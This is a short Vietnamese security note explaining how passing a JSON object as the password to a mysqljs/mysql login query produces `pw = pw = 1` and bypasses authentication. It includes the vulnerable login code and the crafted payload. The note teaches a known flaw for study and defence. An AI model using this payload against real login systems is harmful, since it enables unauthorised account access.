
## một số thư viện thực hiện `Client-side SQL Formatting`
### reference
https://flattsecurity.medium.com/finding-an-unseen-sql-injection-by-bypassing-escape-functions-in-mysqljs-mysql-90b27f6542b4

### phân tích
**mysqljs/mysql**

Điều kiện: target không có kiểm tra `typeof`

Đây là thư viện thực hiện encaping dữ liệu vào place holder dữ liệu rồi mới gửi cho SQL server để xử lý. Ví dụ `mysql` trong `node.js`<br>

```javascript
async function doLogin(id, pw) {
    try {
        const result = await query("SELECT * FROM users WHERE id = ? AND pw = ?", [id, pw]);
        if (result.length === 1) {
            return result[0]._id;
        }
    } catch {}
}
```
với function login ở trên , nếu user gửi lên là một object như sau:
```json
{
    "id": "admin",
    "pw": {
        "pw": 1
    }
}
```
thì `typeof id  // string` và `typeof pw  // object` khi chạy `query()` thì thư viện `mysql` sẽ thực hiện format như sau: <br>
`id=admin` , `pw=pw=1` <br>
Chuỗi SQL thực sự gửi lên SQL server: `SELECT * FROM users WHERE id = admin AND pw =pw=1`<br>
Ở tầng SQL server khi gặp dấu `=` liên tiếp thì sẽ so sánh từ trái sang phải. Ví dụ <br>
```sql
SELECT 10 = 10 = 1;
```
so sánh 10=10 sẽ trả về `true` mà trong mysql thì trả về `1` còn là `false` thì trả về `0` . Tiếp theo thì so sánh `1=1`